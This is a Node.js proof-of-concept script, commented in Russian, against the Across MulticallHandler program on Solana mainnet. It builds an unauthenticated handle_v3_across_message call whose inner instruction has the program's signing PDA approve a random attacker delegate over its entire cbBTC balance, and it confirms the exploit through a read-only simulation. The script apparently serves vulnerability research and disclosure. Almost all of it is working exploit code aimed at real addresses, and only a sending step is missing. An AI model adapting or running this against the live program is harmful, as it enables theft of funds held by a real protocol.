#!/usr/bin/env node
// Across MulticallHandler — исполненный PoC через READ-ONLY mainnet-симуляцию.
// simulateTransaction НЕ отправляет транзакцию и не меняет состояние (аналог eth_call).
//
// Доказывает: неаутентифицированный вызов handle_v3_across_message исполняет CPI
// с подписью handler_signer PDA. PoC-CPI = SPL Approve: PDA назначает атакующего
// делегата на свой cbBTC-аккаунт → делегат может transferFrom весь баланс (дренаж).
// Approve выбран потому, что delegate — просто pubkey (не требует существующего аккаунта).
//
// Usage: node across_poc_sim.mjs
import { Connection, PublicKey, TransactionInstruction, Transaction, Keypair } from "@solana/web3.js";
import { TOKEN_PROGRAM_ID } from "@solana/spl-token";
import crypto from "node:crypto";

const RPC = "https://api.mainnet-beta.solana.com";
const PROGRAM = new PublicKey("HaQe51FWtnmaEcuYEfPA7MRCXKrtqptat4oJdJ8zV5Be");
const HANDLER_SIGNER = new PublicKey("FDF3RHJbQmN4usz13Z1rcHDFMoTwNN4VebhgjCeNfntH");
const PDA_ATA = new PublicKey("Gau1M3XDrD6DhX65vFSrs5pgYkSN3jmQkenMG3qs5sm4"); // cbBTC account owned by PDA

const conn = new Connection(RPC, "confirmed");
const disc = crypto.createHash("sha256").update("global:handle_v3_across_message").digest().subarray(0, 8);

const bal = await conn.getTokenAccountBalance(PDA_ATA);
const amount = BigInt(bal.value.amount);
console.log("PDA cbBTC balance (atoms):", amount.toString());

const attackerDelegate = Keypair.generate().publicKey; // любой pubkey, аккаунт не нужен
console.log("attacker delegate:", attackerDelegate.toBase58());

// SPL Token Approve: [4 (u8), amount (u64 LE)]; accounts [source(w), delegate(r), authority(signer)]
const splData = Buffer.alloc(9);
splData.writeUInt8(4, 0);
splData.writeBigUInt64LE(amount, 1);

// CompiledIx { program_id_index: u8, account_key_indexes: Vec<u8>, data: Vec<u8> }
const compiledIx = Buffer.concat([
  Buffer.from([0]),                       // program_id_index = 0 (TOKEN_PROGRAM)
  Buffer.from([3, 0, 0, 0]),              // account_key_indexes len = 3
  Buffer.from([1, 2, 3]),                 // [PDA_ATA, attackerDelegate, handler_signer]
  Buffer.from([splData.length, 0, 0, 0]), // data len
  splData,
]);
const inner = Buffer.concat([Buffer.from([1, 0, 0, 0]), compiledIx]); // Vec<CompiledIx> count=1
const lenBuf = Buffer.alloc(4); lenBuf.writeUInt32LE(inner.length);
const ixData = Buffer.concat([disc, lenBuf, inner]); // Anchor arg message: Vec<u8>

const ix = new TransactionInstruction({
  programId: PROGRAM,
  keys: [
    { pubkey: TOKEN_PROGRAM_ID, isSigner: false, isWritable: false },
    { pubkey: PDA_ATA, isSigner: false, isWritable: true },
    { pubkey: attackerDelegate, isSigner: false, isWritable: false },
    { pubkey: HANDLER_SIGNER, isSigner: false, isWritable: false },
  ],
  data: ixData,
});

const tx = new Transaction().add(ix);
// fee payer: реальный funded System-аккаунт из свежего блока (только для симуляции)
const slot = await conn.getSlot();
const block = await conn.getBlock(slot - 2, { maxSupportedTransactionVersion: 1, transactionDetails: "accounts", rewards: false });
tx.feePayer = block.transactions[0].transaction.accountKeys[0].pubkey;
tx.recentBlockhash = (await conn.getLatestBlockhash()).blockhash;

const sim = await conn.simulateTransaction(tx, undefined, false); // READ-ONLY, sigVerify=false
console.log("\n=== SIMULATION RESULT ===");
console.log("err:", JSON.stringify(sim.value.err));
for (const l of sim.value.logs || []) console.log("  " + l);
if (sim.value.err === null) {
  console.log("\nУСПЕХ: неаутентифицированный CPI с подписью handler_signer исполнился.");
  console.log("PDA назначил атакующего делегата на свой cbBTC-аккаунт → полный дренаж возможен.");
  console.log("Баг подтверждён на ЖИВОМ mainnet-коде (read-only симуляция, без отправки).");
} else {
  console.log("\nСимуляция вернула ошибку (см. logs) — требуется доводка кодирования.");
}